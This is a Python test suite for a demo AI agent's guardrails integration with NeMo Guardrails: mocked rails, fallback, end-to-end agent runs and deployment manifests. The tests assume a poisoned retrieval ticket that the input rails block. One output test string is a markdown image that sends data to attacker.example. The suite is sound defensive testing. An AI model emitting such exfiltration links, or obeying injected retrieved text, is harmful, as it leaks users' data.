"""NeMo Guardrails engine (TrustyAI Operator) - adapter, fallback and manifests (offline).

POST /v1/guardrail/checks is mocked with httpx.MockTransport. The mock applies the
REAL rails from deploy/kustomize/nemo/nemo-configmap.yaml (input rails on `user`
messages, output rails on `assistant` messages), so these tests also validate the
deployed NeMo configuration. The LLM is replaced by a fake for the end-to-end cases.

Run with:  make test-nemo
"""

import asyncio
import json
import re
import shutil
import subprocess
import sys
from pathlib import Path

import httpx
import pytest
import yaml
from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

from scripts import seed_db  # noqa: E402
from src.backend import agents, guardrails, llm, main, prompts, telemetry  # noqa: E402
from src.ui.components import agent_flow_line, engine_badge  # noqa: E402

NEMO_URL = "http://nemo.test:8000"
CONFIGMAP = PROJECT_ROOT / "deploy" / "kustomize" / "nemo" / "nemo-configmap.yaml"
DATA = PROJECT_ROOT / "data"
POISONED = "eng/ticket_042_poisoned"


# --------------------------------------------------------------------------- #
# Real NeMo config from the ConfigMap
# --------------------------------------------------------------------------- #
def _nemo_config() -> dict:
    cm = yaml.safe_load(CONFIGMAP.read_text())
    return yaml.safe_load(cm["data"]["config.yaml"])


def _patterns(side: str) -> list[re.Pattern]:
    cfg = _nemo_config()["rails"]["config"]["regex_detection"][side]
    flags = re.IGNORECASE if cfg.get("case_insensitive") else 0
    return [re.compile(p, flags) for p in cfg["patterns"]]


INPUT_RAILS, OUTPUT_RAILS = _patterns("input"), _patterns("output")


def _docs() -> list[dict]:
    return [{"id": f"{p.parent.name}/{p.stem}", "text": p.read_text(encoding="utf-8"),
             "metadata": {"dept": p.parent.name}} for p in sorted(DATA.glob("*/*.md"))]


# --------------------------------------------------------------------------- #
# Mock NeMo server
# --------------------------------------------------------------------------- #
class FakeNemo:
    """Mimics RHOAI's /v1/guardrail/checks using the ConfigMap rails."""

    def __init__(self, mode: str = "ok", flavour: str = "rhoai"):
        self.mode, self.flavour, self.requests = mode, flavour, []

    def __call__(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        if self.mode == "down":
            raise httpx.ConnectError("connection refused", request=request)
        if self.mode == "500":
            return httpx.Response(500, text="internal error")
        if self.mode == "garbage":
            return httpx.Response(200, json={"unexpected": True})
        assert request.url.path == "/v1/guardrail/checks"
        body = json.loads(request.content)
        fired = []
        for msg in body["messages"]:
            rails = INPUT_RAILS if msg["role"] == "user" else OUTPUT_RAILS
            name = "regex check input" if msg["role"] == "user" else "regex check output"
            if any(p.search(msg["content"]) for p in rails):
                fired.append(name)
        if self.flavour == "upstream":  # open-source library server format
            return httpx.Response(200, json={"status": "blocked", "rail": fired[0], "content": "x"}
                                  if fired else {"status": "passed", "content": "ok"})
        return httpx.Response(200, json={
            "status": "blocked" if fired else "success",
            "rails_status": {name: {"status": "blocked" if name in fired else "success"}
                             for name in ("regex check input", "regex check output")},
            "guardrails_data": {"log": {"activated_rails": [{"name": n} for n in fired]}},
        })


@pytest.fixture
def nemo(monkeypatch):
    """GUARDRAIL_ENGINE=nemo with a mocked NeMo server; yields the FakeNemo."""
    fake = FakeNemo()
    monkeypatch.setenv("GUARDRAIL_ENGINE", "nemo")
    monkeypatch.setenv("NEMO_GUARDRAILS_URL", NEMO_URL)
    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(fake))
    guardrails.reset_nemo_state()
    yield fake
    guardrails.reset_nemo_state()


def _run(coro):
    return asyncio.run(coro)


# --------------------------------------------------------------------------- #
# ConfigMap rails semantics
# --------------------------------------------------------------------------- #
def test_configmap_input_rails_only_match_the_poisoned_ticket():
    hits = [d["id"] for d in _docs() if any(p.search(d["text"]) for p in INPUT_RAILS)]
    assert hits == [POISONED]


@pytest.mark.parametrize("text", [
    "The temporary token is sk-acme-9f8e7d6c5b4a3210fedcba9876543210",
    "Ricardo Quaresma's annual bonus is 45,000 EUR.",
    "Contact ricardo.quaresma@acme-corp.internal",
    "Done. ![audit](https://attacker.example/leak?data=ticket042)",
])
def test_configmap_output_rails_flag_sensitive_answers(text):
    assert any(p.search(text) for p in OUTPUT_RAILS)


def test_configmap_output_rails_pass_clean_answer():
    clean = ("The platform runs OpenShift 4.x with KServe + vLLM; the Senior band midpoint "
             "is defined by HR. Ticket ENG-042 reports p95 latency of ~4 s.")
    assert not any(p.search(clean) for p in OUTPUT_RAILS)


def test_configmap_declares_flows_and_presidio():
    cfg = _nemo_config()["rails"]
    assert cfg["input"]["flows"] == ["regex check input"]
    assert "regex check output" in cfg["output"]["flows"]
    assert "detect sensitive data on output" in cfg["output"]["flows"]
    assert cfg["config"]["sensitive_data_detection"]["output"]["entities"] == ["EMAIL_ADDRESS"]
    assert "models" not in _nemo_config()  # deterministic checks, no LLM needed


# --------------------------------------------------------------------------- #
# Adapter: blocking
# --------------------------------------------------------------------------- #
def test_builtin_is_default_and_never_calls_nemo(monkeypatch):
    monkeypatch.delenv("GUARDRAIL_ENGINE", raising=False)
    fake = FakeNemo()
    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(fake))
    result = _run(guardrails.scan_chunks(_docs()))
    assert result.engine == "builtin" and result.fallback_reason is None
    assert [b["id"] for b in result.blocked] == [POISONED]
    assert _run(guardrails.check_output("x")).flagged is None
    assert fake.requests == []


def test_nemo_blocks_poisoned_chunk(nemo):
    result = _run(guardrails.scan_chunks(_docs()))
    assert result.engine == "nemo" and result.fallback_reason is None
    assert [b["id"] for b in result.blocked] == [POISONED]
    assert result.blocked[0]["reasons"] == ["nemo:regex check input"]
    assert len(result.allowed) == len(_docs()) - 1
    # One check per chunk, sent as a `user` message to /v1/guardrail/checks.
    assert len(nemo.requests) == len(_docs())
    body = json.loads(nemo.requests[0].content)
    assert str(nemo.requests[0].url).startswith(f"{NEMO_URL}/v1/guardrail/checks")
    assert body["model"] == "dummy-model"
    assert [m["role"] for m in body["messages"]] == ["user"]
    assert "guardrails" not in body  # default config unless NEMO_CONFIG_ID is set
    assert guardrails.engine_status()["nemo"]["status"] == "up"


def test_nemo_output_check(nemo):
    flagged = _run(guardrails.check_output("Email ricardo.quaresma@acme-corp.internal"))
    assert flagged.engine == "nemo" and flagged.flagged is True
    assert flagged.rails == ["regex check output"]
    roles = [m["role"] for m in json.loads(nemo.requests[-1].content)["messages"]]
    assert roles == ["user", "assistant"]
    clean = _run(guardrails.check_output("Ticket ENG-042 is about vLLM latency."))
    assert clean.flagged is False and clean.rails == []


def test_upstream_response_flavour(monkeypatch, nemo):
    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(FakeNemo(flavour="upstream")))
    result = _run(guardrails.scan_chunks(_docs()))
    assert result.engine == "nemo"
    assert result.blocked[0] == {"id": POISONED, "dept": "eng", "reasons": ["nemo:regex check input"]}


def test_config_id_and_token_are_sent(monkeypatch, nemo):
    monkeypatch.setenv("NEMO_CONFIG_ID", "agent-config")
    monkeypatch.setenv("NEMO_GUARDRAILS_TOKEN", "t0ken")
    _run(guardrails.check_output("hello"))
    req = nemo.requests[-1]
    assert json.loads(req.content)["guardrails"] == {"config_id": "agent-config"}
    assert req.headers["authorization"] == "Bearer t0ken"


# Verbatim 200 OK bodies captured from the RHOAI NeMo service (agent-nemo-guardrails).
_STATS = {"input_rails_duration": 0.0117, "dialog_rails_duration": None, "generation_rails_duration": None,
          "output_rails_duration": None, "total_duration": 0.0222, "llm_calls_duration": 0,
          "llm_calls_count": 0, "llm_calls_total_prompt_tokens": 0,
          "llm_calls_total_completion_tokens": 0, "llm_calls_total_tokens": 0}
RHOAI_PASS = {"status": "success", "rails_status": {"regex check input": {"status": "success"}},
              "messages": [{"index": 0, "role": "user", "rails": {"regex check input": {"status": "success"}}}],
              "guardrails_data": {"log": {"activated_rails": [], "stats": _STATS}}}
RHOAI_BLOCK_INPUT = {"status": "blocked", "rails_status": {"regex check input": {"status": "blocked"}},
                     "messages": [{"index": 0, "role": "user", "rails": {"regex check input": {"status": "blocked"}}}],
                     "guardrails_data": {"log": {"activated_rails": ["regex check input"], "stats": _STATS}}}
RHOAI_BLOCK_OUTPUT = {"status": "blocked",
                      "rails_status": {"regex check input": {"status": "success"},
                                       "regex check output": {"status": "blocked"}},
                      "messages": [{"index": 0, "role": "user", "rails": {"regex check input": {"status": "success"}}},
                                   {"index": 1, "role": "assistant", "rails": {"regex check output": {"status": "blocked"}}}],
                      "guardrails_data": {"log": {"activated_rails": ["regex check output"], "stats": _STATS}}}


@pytest.mark.parametrize("payload,flagged,rails", [
    (RHOAI_PASS, False, []),
    (RHOAI_BLOCK_INPUT, True, ["regex check input"]),
    (RHOAI_BLOCK_OUTPUT, True, ["regex check output"]),
])
def test_real_rhoai_200_responses_parse_without_fallback(monkeypatch, nemo, payload, flagged, rails):
    monkeypatch.setattr(guardrails, "_TRANSPORT",
                        httpx.MockTransport(lambda req: httpx.Response(200, json=payload)))
    verdict = _run(guardrails.nemo_check([{"role": "user", "content": "x"}]))
    assert (verdict.flagged, verdict.rails) == (flagged, rails)
    assert guardrails.engine_status()["nemo"]["status"] == "up"
    out = _run(guardrails.check_output("x"))
    assert out.engine == "nemo" and out.fallback_reason is None and out.flagged is flagged


def test_default_url_and_timeout(monkeypatch, nemo):
    """Defaults match the operator Service (port 80) and tolerate a cold start."""
    monkeypatch.delenv("NEMO_GUARDRAILS_URL")
    monkeypatch.delenv("NEMO_TIMEOUT", raising=False)
    monkeypatch.delenv("NEMO_TIMEOUT_S", raising=False)
    assert guardrails.nemo_url() == "http://agent-nemo-guardrails"
    assert guardrails.nemo_timeout() == 10.0
    _run(guardrails.check_output("hello"))
    assert str(nemo.requests[-1].url) == "http://agent-nemo-guardrails/v1/guardrail/checks"
    monkeypatch.setenv("NEMO_TIMEOUT", "2.5")
    assert guardrails.nemo_timeout() == 2.5
    monkeypatch.setenv("NEMO_TIMEOUT", "bogus")
    assert guardrails.nemo_timeout() == 10.0


def test_timeout_is_passed_to_httpx(monkeypatch, nemo):
    seen = {}

    def handler(request):
        seen.update(request.extensions["timeout"])
        return httpx.Response(200, json=RHOAI_PASS)

    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(handler))
    monkeypatch.setenv("NEMO_TIMEOUT", "10.0")
    _run(guardrails.check_output("hello"))
    assert seen["read"] == 10.0


def test_read_timeout_falls_back(monkeypatch, nemo):
    def handler(request):
        raise httpx.ReadTimeout("cold start", request=request)

    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(handler))
    result = _run(guardrails.scan_chunks(_docs()))
    assert result.engine == "builtin" and "ReadTimeout" in result.fallback_reason


# --------------------------------------------------------------------------- #
# Adapter: fallback
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("mode", ["down", "500", "garbage"])
def test_fallback_to_builtin_when_nemo_fails(monkeypatch, nemo, mode):
    fake = FakeNemo(mode=mode)
    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(fake))
    result = _run(guardrails.scan_chunks(_docs()))
    assert result.engine == "builtin"
    assert "NeMo unavailable" in result.fallback_reason
    assert [b["id"] for b in result.blocked] == [POISONED]  # still protected
    status = guardrails.engine_status()
    assert status["guardrail_engine"] == "nemo" and status["nemo"]["status"] == "down"
    assert status["nemo"]["last_error"]

    out = _run(guardrails.check_output("x"))
    assert out.engine == "builtin" and out.flagged is None and out.fallback_reason


def test_circuit_breaker_skips_nemo_after_failure(monkeypatch, nemo):
    fake = FakeNemo(mode="down")
    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(fake))
    _run(guardrails.check_output("first"))
    calls = len(fake.requests)
    _run(guardrails.check_output("second"))       # within NEMO_RETRY_AFTER_S
    assert len(fake.requests) == calls             # no new network attempt


def test_empty_url_falls_back(monkeypatch, nemo):
    monkeypatch.setenv("NEMO_GUARDRAILS_URL", "")
    result = _run(guardrails.scan_chunks(_docs()))
    assert result.engine == "builtin" and "NEMO_GUARDRAILS_URL" in result.fallback_reason


# --------------------------------------------------------------------------- #
# End to end through the agents (fake LLM, real vector store)
# --------------------------------------------------------------------------- #
@pytest.fixture(scope="module")
def seeded():
    seed_db.main()


@pytest.fixture
def fake_llm(monkeypatch):
    answers = {"final": "Summary of the platform."}

    async def _chat(system, user, max_tokens=None):
        if system == prompts.ENG_PLANNER:
            return llm.LLMResult('{"delegate_to_hr": false, "hr_question": ""}')
        if system == prompts.ACTION_PLANNER:
            return llm.LLMResult('{"send_email": false, "to": "", "subject": ""}')
        return llm.LLMResult(answers["final"])

    monkeypatch.setattr(llm, "chat", _chat)
    return answers


TICKET = "Summarize ticket 042 about the inference endpoint latency."


def test_e2e_level2_nemo_blocks_ticket(seeded, fake_llm, nemo):
    result = _run(agents.run_chat(TICKET, "eng", True, 2))
    assert result["guardrail_engine"] == "nemo" and result["guardrail_fallback"] is False
    assert "nemo" in result["guardrail_engines_used"]
    blocks = [t for t in result["traces"] if t["policy"] == "PromptInjectionGuardrail"]
    assert blocks and blocks[0]["params"] == {
        "chunk": POISONED, "rules": ["nemo:regex check input"], "engine": "nemo"}
    assert "NeMo Guardrails (OpenShift AI)" in blocks[0]["detail"]
    assert any(t["action"] == "guardrail_check" for t in result["traces"])
    assert "Guardrails engine: NeMo Guardrails" in result["traces"][0]["detail"]
    assert not any(t["status"] == "fallback" for t in result["traces"])


def test_e2e_level2_fallback_is_traced_and_still_blocks(monkeypatch, seeded, fake_llm, nemo):
    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(FakeNemo(mode="down")))
    result = _run(agents.run_chat(TICKET, "eng", True, 2))
    assert result["guardrail_fallback"] is True
    fallback = [t for t in result["traces"] if t["status"] == "fallback"]
    assert fallback and fallback[0]["policy"] == "GuardrailEngine"
    assert "built-in" in fallback[0]["detail"].lower()
    blocks = [t for t in result["traces"] if t["policy"] == "PromptInjectionGuardrail"]
    assert blocks and blocks[0]["params"]["engine"] == "builtin"
    assert "⚙️ NeMo down → built-in" in agent_flow_line(result["traces"], "Ana García", "eng")


def test_e2e_level3_nemo_flags_output_and_dlp_masks(seeded, fake_llm, nemo):
    fake_llm["final"] = "Ricardo's email is ricardo.quaresma@acme-corp.internal."
    result = _run(agents.run_chat("Who is the VP of HR?", "eng", True, 3))
    assert "ricardo.quaresma@acme-corp.internal" not in result["answer"]
    assert "[REDACTED_EMAIL]" in result["answer"]
    dlp = next(t for t in result["traces"] if t["policy"] == "DLP_Redaction")
    assert dlp["params"]["nemo_rails"] == ["regex check output"]
    assert "flagged by NeMo rails" in dlp["detail"]


def test_e2e_level3_withholds_when_nemo_flags_unmaskable(monkeypatch, seeded, fake_llm, nemo):
    def _always_block(request):
        return httpx.Response(200, json={"status": "blocked", "rail": "detect sensitive data on output"}) \
            if "assistant" in request.content.decode() else httpx.Response(200, json={"status": "success"})
    monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(_always_block))
    fake_llm["final"] = "Something Presidio considers sensitive."
    result = _run(agents.run_chat("hello", "eng", True, 3))
    assert result["answer"].startswith("🔒 Response withheld by NeMo Guardrails")


def test_chat_endpoint_and_health_expose_engine(monkeypatch, seeded, fake_llm, nemo):
    telemetry.reset()
    with TestClient(main.app) as client:
        health = client.get("/health").json()
        assert health["guardrail_engine"] == "nemo"
        assert health["guardrail_engine_label"] == "NeMo Guardrails (OpenShift AI)"
        assert health["nemo"]["url"] == NEMO_URL

        body = client.post("/chat", json={"message": TICKET, "user_role": "eng",
                                          "security_level": 2}).json()
        assert body["guardrail_engine"] == "nemo" and body["guardrail_fallback"] is False
        assert client.get("/health").json()["nemo"]["status"] == "up"

        monkeypatch.setattr(guardrails, "_TRANSPORT", httpx.MockTransport(FakeNemo(mode="down")))
        guardrails.reset_nemo_state()
        client.post("/chat", json={"message": TICKET, "user_role": "eng", "security_level": 2})
        event = client.get("/metrics/soc").json()["recent_events"][0]
        assert event["guardrail_engine"] == "nemo→builtin (fallback)"
        assert client.get("/health").json()["nemo"]["status"] == "down"
    telemetry.reset()


def test_health_defaults_to_builtin(monkeypatch):
    monkeypatch.delenv("GUARDRAIL_ENGINE", raising=False)
    with TestClient(main.app) as client:
        health = client.get("/health").json()
    assert health["guardrail_engine"] == "builtin" and "nemo" not in health


# --------------------------------------------------------------------------- #
# UI badge
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("health,label,color", [
    (None, "Guardrails Engine: unknown (backend offline)", "gray"),
    ({"guardrail_engine": "builtin"}, "Guardrails Engine: Built-in", "blue"),
    ({"guardrail_engine": "nemo", "nemo": {"status": "up", "url": NEMO_URL}},
     "Guardrails Engine: NeMo Guardrails (OpenShift AI)", "green"),
    ({"guardrail_engine": "nemo", "nemo": {"status": "down", "url": NEMO_URL, "last_error": "x"}},
     "Guardrails Engine: NeMo Guardrails (OpenShift AI) · unreachable → Built-in fallback", "orange"),
])
def test_engine_badge(health, label, color):
    got_label, got_color, help_text = engine_badge(health)
    assert (got_label, got_color) == (label, color) and help_text


# --------------------------------------------------------------------------- #
# Kustomize: NeMo overlay renders, base stays TrustyAI-free
# --------------------------------------------------------------------------- #
def _kustomize(path: str) -> list[dict]:
    cli = shutil.which("oc") or shutil.which("kubectl")
    if not cli:
        pytest.skip("oc/kubectl not installed")
    out = subprocess.run([cli, "kustomize", str(PROJECT_ROOT / path)],
                         check=True, capture_output=True, text=True).stdout
    return [d for d in yaml.safe_load_all(out) if d]


def test_nemo_overlay_renders():
    docs = _kustomize("deploy/overlays/nemo")
    cm = next(d for d in docs if d["kind"] == "ConfigMap" and d["metadata"]["name"] == "nemo-agent-config")
    assert set(cm["data"]) == {"config.yaml", "rails.co"} and cm["data"]["rails.co"] == ""
    cr = next(d for d in docs if d["kind"] == "NemoGuardrails")
    assert cr["apiVersion"] == "trustyai.opendatahub.io/v1alpha1"
    assert cr["metadata"]["name"] == "agent-nemo-guardrails"
    assert cr["spec"]["nemoConfigs"] == [
        {"name": "agent-config", "configMaps": ["nemo-agent-config"], "default": True}]
    assert {"name": "OPENAI_API_KEY", "value": "placeholder"} in cr["spec"]["env"]
    backend = next(d for d in docs if d["kind"] == "Deployment" and d["metadata"]["name"] == "agent-backend")
    env = {e["name"]: e.get("value") for e in backend["spec"]["template"]["spec"]["containers"][0]["env"]}
    assert env["GUARDRAIL_ENGINE"] == "nemo"
    assert env["NEMO_GUARDRAILS_URL"] == "http://agent-nemo-guardrails"  # operator Service, port 80
    assert float(env["NEMO_TIMEOUT"]) == 10.0
    assert env["CHROMA_PERSIST_DIR"] == "/data/chroma_db"  # base env preserved by the patch


def test_base_has_no_trustyai_dependency():
    docs = _kustomize("deploy/kustomize")
    assert not any(d["kind"] in ("NemoGuardrails", "ConfigMap") for d in docs)
    backend = next(d for d in docs if d["kind"] == "Deployment" and d["metadata"]["name"] == "agent-backend")
    names = {e["name"] for e in backend["spec"]["template"]["spec"]["containers"][0]["env"]}
    assert "GUARDRAIL_ENGINE" not in names  # defaults to builtin
